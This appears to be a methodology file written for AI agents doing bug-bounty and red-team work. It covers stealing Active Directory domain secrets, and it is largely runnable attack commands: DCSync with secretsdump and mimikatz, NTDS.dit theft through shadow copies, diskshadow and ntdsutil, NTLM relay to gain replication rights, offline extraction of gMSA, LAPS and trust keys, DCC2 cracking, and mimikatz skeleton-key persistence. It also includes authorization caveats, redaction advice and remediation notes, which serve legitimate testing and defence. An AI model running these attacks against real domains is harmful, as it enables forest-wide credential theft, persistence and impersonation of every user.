---
technology: "NTDS.dit / DC secrets"
kind: bug-bounty-methodology
audience: ai-agent
family: directory-services
version: "1.2"
source: "corpus-mined methodology v1.0 (40 machines) expanded 2026-12-03 to the FastAPI methodology standard"
provenance: "corpus-mined (40 machines; local-SAM-only secretsdump users (4 files) are tracked by [[windows-secrets]]) + upstream-verified: impacket secretsdump.py source (methods and flags), Microsoft AD-schema extended-right pages (GUIDs), learn.microsoft ntdsutil IFM page, hashcat v8 example-hash table (2100 DCC2 / 1000 NTLM). Lab-safe placeholders throughout. Verified 2026-11-12. Supplement 2026-11-13: source: six2dez/pentest-book (post-exploitation/windows/README.md and ad/README.md, no license — rewritten with attribution), accessed 2026-11-13; adds the SeBackupPrivilege route, LM-era filter, skeleton-key endgame note. Enrichment 2026-12-03 (last-refresh): deepened every phase with preconditions / expected output / decision points / evidence, added where-the-money triage, DSInternals offline-extraction depth, VULNERABLE/SECURE config pairs, noise-discipline, a current-year CVE table, coverage-closeout and a References trail. Sources consulted and verified: impacket secretsdump.py source (sources.debian.org, 0.13.0 — `-just-dc-user` implies `-just-dc` / DRSUAPI-only, `-history`, `-user-status`, `-pwd-last-set`, LOCAL mode); SpecterOps 'Juicing ntds.dit Files' (Grafnetter, 2025-08-14) + DSInternals docs (Get-BootKey, Get-ADDBAccount, Get-ADDBServiceAccount, Get-ADDBTrust, LAPS/RODC); Akamai 'Abusing dMSA' + 'BadSuccessor is dead' (Golden dMSA, CVE-2025-53779); CVE-2026-70229 LDAP-signing-bypass→relay→DCSync (SpecterOps/MSRC, Oct 2026 — affected builds to be confirmed in MS Security Update Guide); hashcat example-hash table. accessed 2026-12-03."
last-refresh: "2026-12-03"
---

# NTDS.dit bug bounty methodology

Target model: AD domain EXAMPLE.COM, DC dc01.example.com (198.51.100.10); foothold
ranges from "replication rights via ACL abuse" to "admin on the DC" to "a backup
share". Companion overview: [[ntds|NTDS.dit / DC secrets]]. Cross-units: the rights
that gate DCSync are read via [[ldap-ad]] and abused per [[ad-acl]]; harvested hashes
feed [[ntlm]] (pass-the-hash) and [[kerberos]] (krbtgt → golden ticket).

**Audience and rules of engagement.** This is a reference for operators working under
written authorization — a bug-bounty program with AD in scope, or a red-team / assumed-breach
engagement. Everything below is single-request where it can be, and the few genuinely
state-changing primitives (creating a shadow copy, writing an ACE, injecting a skeleton key,
creating a dMSA) are gated and called out as such. DCSync and DIT theft move *every credential
in the forest*; treat the haul as the crown-jewel exfil it is — minimize what you pull, store it
encrypted, and destroy it at engagement end. Nothing here is a license to dump at volume or to
touch production krbtgt material without the engagement explicitly permitting it.

## Where the money is (triage priority)

The center of gravity is **rights, not exploits**: the question is never "is there a CVE" but
"what does my current principal already let me replicate or read offline." Rank by that.

| Priority | Class | Why it pays | Typical severity |
|---|---|---|---|
| 1 | DCSync with the two replication rights you *already* hold | one quiet RPC call → krbtgt + every hash, no code on the DC | Critical |
| 2 | ACL/delegation path that *grants* those rights (gMSA, OU, group, GenericAll) | turns a mid-tier foothold into #1 | Critical |
| 3 | File theft on a DC (VSS / diskshadow / IFM / SeBackupPrivilege) | offline DIT = same secrets, none of the runtime guards | Critical |
| 4 | Stolen backup containing ntds.dit + SYSTEM | full domain compromise with **zero** DC access | Critical |
| 5 | Relay-to-DCSync chains (coercion → NTLM relay, e.g. CVE-2026-70229) | no creds at all on modern-but-unpatched DCs | Critical |
| 6 | Golden gMSA / Golden dMSA from an offline DIT (KDS Root Key in the DIT) | forge managed-account creds forest-wide, replication-free | Critical |
| 7 | Offline secrets beyond NT hashes (LAPS, trust keys, DPAPI backup key, Kerberos keys) | lateral + persistence without touching the DC again | High–Critical |
| 8 | DCC2 credential-cache from any member host | slow-crack domain creds (hashcat 2100) | Medium |

Phase order: **0 rights audit → 1 DCSync (preferred) → 2 file theft → 3 offline
extraction → 4 credential-cache chain → 5 endgame use.** Work them in order; do not skip to
invasive file theft (Phase 2) while an un-audited ACL (Phase 0→1) might hand you DCSync for a
single request.

The same surfaces, as a `surface × gate × min-privilege × payoff` view:

| Surface | Gate | Min privilege | Payoff |
|---|---|---|---|
| DCSync (secretsdump -just-dc) | DS-Replication-Get-Changes + Get-Changes-All | those extended rights (DA/EA or ACL-granted) | every hash/key in the domain |
| DCSync (mimikatz lsadump::dcsync) | same rights, from Windows | same | same, per-account targeted |
| VSS snapshot theft (vssadmin) | admin/SYSTEM on DC | local admin on DC | locked NTDS.dit copy |
| diskshadow script theft | admin/SYSTEM on DC | local admin on DC | same, scriptable when vssadmin is watched |
| ntdsutil IFM | admin on DC | Administrator on DC | DIT+hives archive, built-in tool |
| Backup theft | read on backup store | whatever reads the share | DIT+SYSTEM+SECURITY offline |
| Offline secretsdump | files in hand | none (offline) | NT hashes, Kerberos keys, LSA secrets |
| Credential cache (DCC2) | SECURITY hive from any member host | SYSTEM on that host | slow-crack domain creds (hashcat 2100) |

## Phase 0 — Audit what you actually hold

**Precondition:** any authenticated domain context (a user, a service account, a machine
account) that can bind LDAP to the DC. **Goal:** decide, before touching anything, whether you
are already a one-request DCSync away from the whole domain.

Check the effective ACL on the domain NC for your principal (via [[ad-acl]]
tooling — or raw LDAP GUID join in [[ldap-ad]]): the two extended rights that
gate everything here, verified from Microsoft's AD-schema pages:

- `DS-Replication-Get-Changes` — display "Replicating Directory Changes" —
  Rights-GUID `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2`
- `DS-Replication-Get-Changes-All` — display "Replicating Directory Changes
  All", described as "allows the replication of secret domain data" —
  Rights-GUID `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`

Holding both ⇒ DCSync. Holding neither ⇒ you need DC-local admin (Phase 2) or a
backup (Phase 2c). BloodHound marks these edges for you.

### 0.1 Reading the edge yourself

```bash
# BloodHound: the DCSync / GetChanges / GetChangesAll edges land on your owned principals.
# Cypher the collector already supports:
#   MATCH p=(n)-[:DCSync|GetChanges|GetChangesAll]->(:Domain) RETURN p

# PowerView (Windows side) — enumerate who holds the replication rights on the domain head
Get-DomainObjectAcl -SearchBase "DC=example,DC=com" -ResolveGUIDs |
  ? { $_.ObjectAceType -match 'Replication-Get-Changes' } |
  select SecurityIdentifier, ObjectAceType

# Linux side — dump the nTSecurityDescriptor DACL and look for the two GUIDs
impacket-dacledit -action read -principal 'youruser' -target-dn 'DC=example,DC=com' \
  example.com/youruser:'Password123!' -dc-ip 198.51.100.10
```

Expected output: a line resolving your SID (or a group you are in) to
`ControlAccess` on `DS-Replication-Get-Changes-All`. **If you see both rights for a principal you
control, stop auditing and go to Phase 1** — further enumeration is noise.

### 0.2 The grant, not just the holder

If you do *not* hold the rights, the finding is often the path that lets you *write* them. These
are the [[ad-acl]] primitives worth checking before any file theft:

- `WriteDacl`/`Owner`/`GenericAll` on the domain object → add the two ACEs to yourself.
- `GenericAll`/`AddMember` on a group that already holds them.
- Control of a gMSA/dMSA whose account holds them.
- `GenericWrite` on a user you can then target with other [[ad-acl]] abuse.

Writing an ACE is **state-changing** — gate it on the engagement, record the before/after DACL,
and revert at closeout.

```python
# VULNERABLE (finding) — a non-tier-0 group was granted Get-Changes-All on the domain head.
#   Observed shape in BloodHound: (ServiceDesk)-[:GetChangesAll]->(example.com)
#   Any member of ServiceDesk can DCSync. This is the #2 payoff above.

# SECURE (remediation to cite) — the replication rights live ONLY on DCs' own machine accounts,
#   the built-in Domain/Enterprise Admins, and the AD-connect/replication service principals,
#   all tier-0. No human-populated or help-desk group appears on the Get-Changes-All ACE.
```

**Evidence to capture:** the exact ACE (principal SID → right GUID → `ControlAccess`), the
BloodHound path screenshot, and a one-line statement of the minimum privilege that reaches it.
Report *before* you exercise it — the ACL read alone is the proof of exposure.

## Phase 1 — DCSync (no code on the DC)

**Precondition:** the two replication rights (held or just-granted), plus RPC reach to the DC's
DRSUAPI endpoint ([[rpc]]). **Noise note:** `-just-dc` replicates the whole directory — one burst
of DRSGetNCChanges traffic. The quiet, surgical form is `-just-dc-user krbtgt` (one account), and
it is all you need to prove the finding.

```bash
# whole-domain dump, NTLM session (field-common)
impacket-secretsdump example.com/user:'Password123!'@198.51.100.10 -just-dc

# one account (the classic: krbtgt or Administrator — field-observed)
impacket-secretsdump example.com/user:'Password123!'@198.51.100.10 -just-dc-user krbtgt

# Kerberos session (NTLM-blocked estates)
KRB5CCNAME=admin.ccache impacket-secretsdump -k -no-pass example.com -just-dc-user Administrator

# Windows-side equivalent (observed: earlier-era engagements)
mimikatz # lsadump::dcsync /domain:example.com /dc:dc01.example.com /user:EXAMPLE\krbtgt
```

Expected output: `[*] Using the DRSUAPI method to get NTDS.DIT secrets`, then
per-account lines `EXAMPLE\user:1103:aad3b…:31d6f…:::` (RID:LM:NT). The
`-just-dc-ntlm` form drops Kerberos keys; default output includes AES keys
(usable for [[kerberos]] overpass-the-hash / forgery). `-just-dc-user krbtgt` is DRSUAPI-only and
implies `-just-dc` (verified from the secretsdump help text), so you cannot combine it with offline
`LOCAL` parsing — `-just-dc-user` is a replication-path flag.

Decision point: failure `session_error`/access-denied means rights are absent —
do NOT retry; audit the ACL instead ([[ad-acl]] — owneredit/daclrestore-style
paths can grant them).

### 1.1 Relay-to-DCSync (no credentials at all)

When you hold *no* usable domain credential but can coerce a DC or a privileged host to
authenticate to you, an NTLM relay to LDAP can grant your controlled account the replication rights
(or DCSync directly from a relayed DC machine account). The current, technique-defining instance is
**CVE-2026-70229** (Windows Server AD DS LDAP signing bypass, patched October 2026): after
reauthentication the DC verifies the LDAP signature under one identity but applies directory
permissions under another, so an NTLM relay succeeds *even when LDAP signing is required*. The chain
is coercion ([[rpc]]/PetitPotam-class) → relay the DC's machine account to LDAP → DCSync. It does
not apply to LDAPS/636. Confirm affected builds in Microsoft's Security Update Guide before asserting
a target is vulnerable; the live technique is the coercion→relay→replication primitive, not the CVE
number.

```bash
# relay target is LDAP on the DC; ntlmrelayx can add the replication ACEs on a successful relay
impacket-ntlmrelayx -t ldap://198.51.100.10 --escalate-user youruser
# then coerce (authorized engagements only) and, on success, run Phase 1 as 'youruser'
```

**Evidence to capture (Phase 1):** the `DRSUAPI method` banner, the `krbtgt` line (NT hash +
`aes256` key) with the hash value **redacted to its first/last bytes** in the report, the bound
principal, and whether the session rode NTLM or Kerberos. One single-account dump is sufficient
proof; do not re-run `-just-dc` repeatedly.

## Phase 2 — File theft (admin on the DC)

**Precondition:** local admin / SYSTEM on a DC (or a holder of SeBackupPrivilege — see S1). The DIT
is locked by LSASS; every method below manufactures a consistent copy. **Decision point:** prefer
the method that matches what the estate watches — `vssadmin` is the loudest and most-signatured;
`diskshadow` scripts and `ntdsutil` IFM are the quieter, "living-off-the-land" moves. Every route
must also carry out the **SYSTEM** hive (bootkey) or the offline parse is impossible.

```powershell
# 2a. vssadmin (legacy default — the vssadmin-create-shadow family)
vssadmin create shadow /for=C:
copy "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit" C:\temp\ntds.dit
copy "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM" C:\temp\SYSTEM

# 2b. diskshadow (scriptable when vssadmin is monitored — field-observed)
#   shadow.script:
#     set context persistent
#     set metadata C:\temp\meta.cab
#     begin backup
#     add volume C: alias myshadow
#     create
#     expose %myshadow% S:
#     end backup
diskshadow /s shadow.script
robocopy S:\Windows\NTDS C:\temp ntds.dit
robocopy S:\Windows\System32\config C:\temp SYSTEM SECURITY

# 2c. ntdsutil IFM — the built-in packager
ntdsutil
  activate instance ntds
  ifm
  create full C:\temp\ifm
#   → C:\temp\ifm\Active Directory\ntds.dit + registry\SYSTEM (+SECURITY)

# 2d. reg save for the hives (any of the above still needs these if not in the set)
reg save hklm\system C:\temp\SYSTEM
reg save hklm\security C:\temp\SECURITY
```

Expected output: `vssadmin` prints `Successfully created shadow copy for 'C:\'` and a
`Shadow Copy Volume Name` you reference in the `copy`. `ntdsutil … create full` ends with
`IFM media created successfully in C:\temp\ifm`. A missing/locked-file error on a direct
`copy C:\Windows\NTDS\ntds.dit` is the expected proof that you *need* the snapshot path — the file
is held open.

**Decision point — remote, no interactive shell:** secretsdump can trigger a remote VSS snapshot
itself (`-use-vss`) over an admin SMB session, producing the same offline material without dropping a
script:

```bash
impacket-secretsdump example.com/administrator:'Password123!'@198.51.100.10 -use-vss
```

**2e. Backup theft (no DC access at all).** Hunt backup stores for the same
three files inside archives (observed shapes: a
`Support/Backups/Active Directory/ntds.dit` path; a browsable backup folder tree;
a `sam,system,ntds.dit -dest dump.zip` zip). A DIT+SYSTEM pair from
yesterday's backup is as good as today's. This is the #4 payoff — full domain compromise with zero
touch on a DC, and the hardest for the defender to catch, since reading a file share is not a DC
event. **Evidence:** the archive path, a directory listing proving the triad is present, and a hash
count from the offline parse — never the hashes themselves in the report body.

## Phase 3 — Offline extraction

**Precondition:** `ntds.dit` + the `SYSTEM` hive in hand (SECURITY optional, for LSA secrets). Two
toolchains: impacket (cross-platform, fast) and DSInternals (PowerShell, deepest secret coverage).

```bash
# full local parse
impacket-secretsdump -system SYSTEM -security SECURITY -ntds ntds.dit LOCAL
#   LOCAL mode requires SYSTEM (or -bootkey) — verified from the secretsdump source
#   output: [*] Reading and decrypting hashes from ntds.dit

# just the DIT (no LSA secrets)
impacket-secretsdump -system SYSTEM -ntds ntds.dit LOCAL

# previous password hashes too (rotation survivors), with account state
impacket-secretsdump -system SYSTEM -ntds ntds.dit LOCAL -history -user-status -pwd-last-set
#   -history dumps prior NT hashes; -user-status flags disabled accounts;
#   -pwd-last-set appends pwdLastSet so you can age the hashes (all three verified from source)

# sqlite tooling for targeted browsing (observed: ntdsdotsqlite)
```

**Why `-history` matters beyond rotation.** Every historical NT hash is also a shucking candidate: old passwords are frequently *still in use* on another account, tier, or domain. A DCSync or offline DIT dump with `-history` is the richest NT-hash wordlist you will ever hold — feed it to hashcat's NT-candidate modes against any NT-keyed capture (roasts, NetNTLMv1/v2, DCC/DCC2) to prove reuse and pivot with PtH. The technique home, mode table, and limits: the hash-shucking supplement in [[ntlm]].

Why SYSTEM is mandatory: the DIT's secrets are encrypted with keys derived from
the **bootkey (SYSKEY)** stored in the SYSTEM hive — Microsoft's own ADDSDeployment
still carries the `-installationmediapath` + `-syskey` parameter pair for
IFM-based installs, a living reminder that the pair travels together.

Expected outputs: NT hashes (`user:1103:aad3b…:nt…:::`), Kerberos AES keys
(`aes256-hmac-sha384-…`), NTLM/SPN cleartext secrets in `[*] $MACHINE.ACC`,
gMSA passwords (`gMSA` lines — `gservice:_gmsa_<hex>:::`), LSA secrets
(DCC cache, trust keys) from the SECURITY hive.

### 3.1 DSInternals — everything the DIT holds, offline

impacket gives you hashes fast; DSInternals (Grafnetter) extracts the *rest* of what the DIT
encrypts, offline, with the bootkey. Verified from the SpecterOps "Juicing ntds.dit" writeup and the
DSInternals docs:

```powershell
# bootkey from the offline SYSTEM hive (or an IFM registry\SYSTEM)
$key = Get-BootKey -SystemHiveFilePath C:\temp\SYSTEM

# every account → hashcat-ready NT hashes (verified form from the SpecterOps writeup)
Get-ADDBAccount -All -DatabasePath C:\temp\ntds.dit -BootKey $key `
  -ExportFormat HashcatNT | Where-Object NTHash -ne $null
#   -ExportFormat also takes JohnNT / PwDump; it auto-selects the attribute set it needs

# one principal (quiet) — krbtgt, with full secrets
Get-ADDBAccount -DistinguishedName 'CN=krbtgt,CN=Users,DC=example,DC=com' `
  -DatabasePath C:\temp\ntds.dit -BootKey $key -Properties All

# trust passwords → cross-forest Kerberos keys (AES256/AES128/DES)
Get-ADDBTrust -DatabasePath C:\temp\ntds.dit -BootKey $key
```

What this reaches that a plain hash dump does not — each is its own follow-on primitive:

- **Supplemental credentials** — Kerberos keys + MD5 hashes per account.
- **gMSA / dMSA managed passwords** — DSInternals computes them from the **KDS Root Key, which is
  stored inside the DIT** (Configuration partition, forest-wide). An offline DIT therefore yields
  *every* managed-account password without ever touching a DC again — the "Golden gMSA" / "Golden
  dMSA" primitive (NT hash + AES128/256, usable for Silver Tickets):
  `Get-ADDBServiceAccount -DatabasePath C:\temp\ntds.dit`.
- **LAPS / legacy-LAPS / DSRM passwords** — cleartext where readable, or decrypted offline with the
  in-DIT KDS Root Keys: `Get-ADDBAccount -All -DatabasePath C:\temp\ntds.dit -Properties LAPS | %{ $_.LapsPasswords }` (Source column: `CleartextPassword` / `EncryptedPassword` / `EncryptedDSRMPassword`).
- **Trust keys** — inter-forest ticket forgery ([[kerberos]]).
- **DPAPI backup key / roamed credentials** — decrypt any domain user's DPAPI-protected secrets.
- **RODC DITs** — `Get-ADDBAccount -BootKey` now decrypts RODC-origin databases, but the Password
  Replication Policy means only a few hashes are cached; the RODC filtered attribute set (LAPS, KDS,
  BitLocker) never replicates to an RODC, so those come up empty there.

### 3.2 VULNERABLE / SECURE — the KDS Root Key exposure

```powershell
# VULNERABLE (finding) — the KDS Root Key lives in a DIT that reached an offline copy
#   (backup, IFM set, stolen shadow). Every gMSA/dMSA/LAPS/DSRM secret in the forest is now
#   forgeable/decryptable offline, and rotating one managed account does NOT help — the root key
#   derives them all. Golden gMSA recovery requires regenerating the KDS Root Key; Golden dMSA
#   recovery needs an authoritative AD restore.

# SECURE (remediation to cite) — DIT backups and IFM media are tier-0 assets held with the same
#   controls as a live DC: encrypted at rest, access-logged, never on a general file share, and
#   destroyed on schedule. Managed-account security assumes the KDS Root Key is as secret as krbtgt.
```

**Evidence to capture (Phase 3):** the tool banner, a *count* of principals/secrets recovered (not
the values), the single high-value line you need as proof (krbtgt or Administrator) with the hash
redacted, and the derivation chain (bootkey → PEK → secret) in one sentence so the triager sees the
root cause.

## Phase 4 — Credential-cache chain (member hosts)

**Precondition:** SYSTEM on any domain-joined host and its SECURITY hive — no DC access required.
Any member host's SECURITY hive (reg save / secretsdump remote) carries the
last-logon **domain cached credentials (DCC2)** — verified in the secretsdump
source as "LSA Secrets (including cached creds)".

```bash
impacket-secretsdump -security SECURITY -system SYSTEM LOCAL | grep DCC
#   hash shape: $DCC2$1024#username#saltedhash
hashcat -m 2100 dcc.txt /usr/share/wordlists/rockyou.txt   # DCC2 MS Cache 2 — verified mode
```

hashcat 2100 is deliberately slow (username-salted, 1024 iterations by format
definition in the hash string) — crack selectively (high-value names only),
and note DCC2 hashes cannot be passed or relayed; they only crack.

**Evidence:** the `$DCC2$1024#user#…` line (hash redacted), the count of cached identities, and a
note that these are cracking-only — do not overclaim pass-the-hash reach from a DCC2 line.

## Phase 5 — Endgame use of the haul

- Administrator NT hash → pass-the-hash over SMB/WinRM ([[ntlm]]; observed: the
  closing move of most files in this unit).
- `krbtgt` hash/AES key → golden ticket / forged TGT ([[kerberos]]).
- Machine-account hashes → DCSync from "computer" contexts, delegation chains.
- Trust keys → inter-forest ticket forgery ([[kerberos]]).
- gMSA passwords → service-account compromise without ever reading LDAP again.
- `-history` flag (verified from source) dumps *previous* password hashes —
  password-rotation survivors live there.
- **Golden dMSA (post-BadSuccessor-patch).** Even after CVE-2025-53779 closed the *write* path,
  Akamai's follow-up shows a KDS-Root-Key holder can still derive any dMSA's password offline — a
  replication-free secrets path with different telemetry than DCSync. If your Phase 3 DIT yielded the
  KDS Root Key, this is an access/persistence endgame that may evade DCSync-tuned detections.

Every item here is a *use* of already-exfiltrated secrets; forging a golden ticket or injecting
credentials into production is maximally state-changing — gate it explicitly, prefer a scoped proof
(e.g. authenticate as a throwaway target) over touching real privileged accounts, and log it.

## Decision points recap

- Rights say no, host says yes → Phase 2 (snapshot/IFM) not Phase 1.
- EDR watches vssadmin → diskshadow script or IFM (field-observed move).
- No DC access at all → backup hunting (2e) before anything invasive.
- No credentials at all, but coercion is possible → relay-to-DCSync (1.1) on unpatched DCs.
- NTLM blocked (signing/relay hardening) → DCSync rides Kerberos fine (-k).
- Only a member-host shell → Phase 4 cache chain while you work the domain path.
- Offline DIT with a KDS Root Key → DSInternals (3.1) for gMSA/LAPS/trust/DPAPI, not just hashes.

## Noise and scope discipline (what NOT to do at volume)

The whole unit's actions are high-signal; restraint is the tradecraft.

- **One `-just-dc-user krbtgt` proves DCSync.** Do not loop `-just-dc` over the whole domain to
  "confirm" — one replication burst is enough evidence; repeated full dumps are a tuned detection's
  dream.
- **Do not leave shadow copies behind.** If you create one (vssadmin/diskshadow), delete it at
  closeout (`vssadmin delete shadows /shadow={GUID}` / `diskshadow` unexpose) and record that you did.
- **Never crack DCC2 at scale.** hashcat 2100 against the whole cache is wasted GPU and proves
  nothing; crack one or two high-value names to demonstrate the exposure, then stop.
- **Coercion is live-fire.** Relay chains (1.1) coerce real hosts to authenticate; run them only when
  the engagement names coercion as in-scope, against named targets, never broadcast.
- **The haul is crown-jewels.** Store any extracted DIT/hashes encrypted, pull the minimum, and
  destroy it when the report is signed off. Report *counts and one redacted exemplar*, not dumps.
- **ACL writes and ticket forgery are state changes.** Gate, capture before/after, revert.

## Tool map (prose)

impacket secretsdump (remote DRSUAPI, remote VSS, offline LOCAL — the field's
universal tool), ntdsutil/diskshadow/vssadmin/robocopy/reg (native DC-side
packaging), mimikatz lsadump::dcsync (Windows-side replication), DSInternals
(Get-BootKey / Get-ADDBAccount / Get-ADDBServiceAccount / Get-ADDBTrust — deepest offline secret
coverage: LAPS, gMSA/dMSA, trust keys, DPAPI backup key, RODC DITs), ntdsdotsqlite
(offline DIT browsing), impacket-ntlmrelayx (relay-to-replication, 1.1),
BloodHound/PowerView/dacledit (Phase 0 rights audit), hashcat mode 2100 (DCC2) and 1000 (raw NT).
Get-GPPPassword is *not* here — GPP secrets live in [[gpo]]. Local SAM dumps (secretsdump on SAM
hives alone) belong to [[windows-secrets]].

## Verified CVE / technique quick table (current-year weighted)

Per this library's rule, methods are the product — these earn their place because each *defines a
live technique*, not for archaeology. Confirm affected builds against Microsoft's Security Update
Guide before asserting any target is vulnerable.

| ID / name | Year | Technique it enables | Status |
|---|---|---|---|
| CVE-2026-70229 (AD DS LDAP signing bypass) | 2026 | Coercion → NTLM relay to LDAP succeeds *even with LDAP signing required* → add replication ACEs / DCSync (relay a DC machine account). Not applicable to LDAPS/636. | Patched Oct 2026; verify DC builds |
| CVE-2025-53779 ("BadSuccessor" dMSA) | 2025 | Create/edit a dMSA (`msDS-ManagedAccountPrecededByLink`) in a controlled OU → inherit a high-priv account's keys → domain takeover. Post-patch, the **Golden dMSA** offline derivation (Phase 5) persists. Needs a Server 2025 DC + a KDS Root Key. | Write-path patched Aug 2025 |
| Zerologon (CVE-2020-1472) | 2020 | Netlogon crypto flaw → reset the DC machine-account password → DCSync. | Old; one-line context only |
| noPac (CVE-2021-42278/42287) | 2021 | sAMAccountName spoofing → impersonate a DC → DCSync. | Old; one-line context only |
| PetitPotam (CVE-2021-36942) + coercion class | 2021 | Coerce DC auth → feed relay chains (incl. 1.1). | Old primitive, still the coercion half of modern relay chains |

The two rows that matter this cycle are the top two: **relay-to-DCSync** (no creds) and
**Golden dMSA** (replication-free, DCSync-detection-evading). Everything below them is one-line
context — the ACL/rights audit of Phase 0 subsumes the "is there a CVE" question for a patched
estate.

## Coverage closeout — falsifiable claims

Know when you are done. Frame coverage as claims you *tried to disprove and could not* — a claim you
attacked and could not break is evidence; a ticked box is not.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| My current principal can DCSync the domain | every DCSync/GetChanges(-All) edge in BloodHound lands only on tier-0 principals, and `-just-dc-user krbtgt` returns access-denied (Phase 0, 1) |
| An ACL/delegation path *grants* me the replication rights | no WriteDacl/Owner/GenericAll/group-add path from an owned principal reaches the domain head or a rights-holding group (0.2) |
| A DC's DIT is reachable without DC admin | no backup store, IFM set, or exposed shadow copy holds ntds.dit + SYSTEM (2e) |
| A coercion→relay chain reaches replication | DCs enforce LDAP signing+channel binding on a patched build and coercion paths are closed (1.1) |
| An offline DIT yields secrets beyond NT hashes | the DIT never left the DC, so there is no offline copy to parse (Phase 3) — this one is usually *not* closable once a backup exists |
| The KDS Root Key is as protected as krbtgt | no offline DIT copy exists in which the KDS Root Key could be read (3.1–3.2) |
| DCC2 caches hand over domain creds | member-host SECURITY hives yield no crackable high-value DCC2 within the authorized wordlist budget (Phase 4) |

The claim you can rarely close from outside the DC: once an **offline DIT copy exists** (backup, IFM,
shadow), every secret in it — hashes, Kerberos keys, LAPS, gMSA/dMSA via the KDS Root Key, trust
keys, DPAPI backup key — is recoverable with no further DC access. Name that as a backup-handling and
tier-0 requirement on the customer, not a property the DC can enforce.

## Supplement (2026-11-13) — deltas from six2dez/pentest-book

Rewritten from six2dez/pentest-book (`post-exploitation/windows/README.md` + `ad/README.md`, no license — rewritten with attribution), accessed 2026-11-13. Diff-first: DCSync, the VSS/diskshadow/IFM theft set, offline extraction, DCC2 and the endgame uses were already documented — three deltas below. (The source also claims "dcsync requires 3 permissions"; the two extended rights in Phase 0 are the documented pair — a third, Get-Changes-In-Filtered-Set, only matters for objects hidden behind a filtered attribute set.)

**S1. Backup Operators can ship the DIT without being admins.** Membership in Backup Operators (or holding SeBackupPrivilege alone) is its own Phase 2 route: the privilege lets its holder back up ANY file regardless of ACL. The classic shape on a DC: `diskshadow` script (Phase 2b) to snapshot, then `robocopy /b S:\Windows\NTDS C:\temp ntds.dit` — the `/b` (backup mode) flag is what exercises the privilege — plus `reg save` for the SYSTEM hive. Local logon on the DC (RDP/interactive) is the practical gate; pair with SeRestorePrivilege holders, who can overwrite protected files on the same box.

**S2. LM-era accounts in the dump.** When a dump line still carries a populated LM hash, the account's password is (a) from a pre-modern policy era and (b) trivially recoverable — LM hashes crack to 7-character halves in seconds. Filter them straight out of Phase 3 output: keep every line whose LM field is NOT the empty-lm constant (`aad3b435b51404eeaad3b435b51404ee`); what remains is the quick-win list before any expensive NT cracking.

**S3. Skeleton key — persistence ON the DC, not just extraction.** With SYSTEM on a DC, mimikatz `misc::skeleton` patches LSASS to accept the password "mimikatz" for ANY account while real passwords keep working — instant domain-wide backdoor, gone at reboot (re-inject to persist). It is the post-dump move when the engagement goal is access instead of hash inventory; detection-side, it forces Kerberos downgrade behavior (RC4 appearing in an AES estate), which the report should note as the tell.

## References

Verification trail for the enrichment (accessed 2026-12-03); corpus-grounded field notes above are
unchanged except where a fact was deepened with these primary/secondary sources.

- impacket `secretsdump.py` source (flags `-just-dc`/`-just-dc-user`/`-use-vss`/`-history`/`-user-status`/`-pwd-last-set`, LOCAL mode, DRSUAPI vs VSS methods) — https://sources.debian.org/src/impacket/0.13.0-2/examples/secretsdump.py
- Microsoft AD control-access rights (DS-Replication-Get-Changes `1131f6aa-…`, Get-Changes-All `1131f6ad-…`) — https://learn.microsoft.com/en-us/windows/win32/adschema/r-ds-replication-get-changes-all
- Microsoft ntdsutil IFM (`create full`, ADDSDeployment `-installationmediapath`/`-syskey`) — https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ntdsutil
- DSInternals offline DIT attacks — SpecterOps, "Juicing ntds.dit Files to the Last Drop" (Grafnetter, 2025-08-14) — https://specterops.io/blog/2025/08/14/juicing-ntds-dit-files-last-drop-dsinternals-powershell-active-directory-offline-attacks/
- DSInternals cmdlet docs (Get-BootKey, Get-ADDBAccount, Get-ADDBServiceAccount, Get-ADDBTrust, export formats) — https://github.com/MichaelGrafnetter/DSInternals/blob/master/Documentation/PowerShell/Readme.md
- Netwrix, offline NTDS extraction with Get-BootKey / Get-ADDBAccount — https://netwrix.com/ntds_dit_security_active_directory.html
- Akamai, "Abusing dMSA for Privilege Escalation in Active Directory" (BadSuccessor, CVE-2025-53779) — https://www.akamai.com/blog/security-research/2025/may/abusing-dmsa-for-privilege-escalation-in-active-directory
- Akamai, "BadSuccessor is Dead: Analyzing the BadSuccessor Patch" (Golden dMSA persists post-patch) — https://www.akamai.com/blog/security-research/badsuccessor-is-dead-analyzing-badsuccessor-patch
- SpecterOps, "Understanding & Mitigating BadSuccessor" — https://specterops.io/blog/2025/05/27/understanding-mitigating-badsuccessor/
- CVE-2026-70229 (AD DS LDAP signing bypass → NTLM relay → DCSync), reporting and analysis — https://cybersecuritynews.com/windows-server-ldap-signing-bypass-flaw/ ; verify affected builds in the MS Security Update Guide (CVE-2026-70229)
- hashcat example-hash table (mode 2100 DCC2 / 1000 NTLM) — https://hashcat.net/wiki/doku.php?id=example_hashes
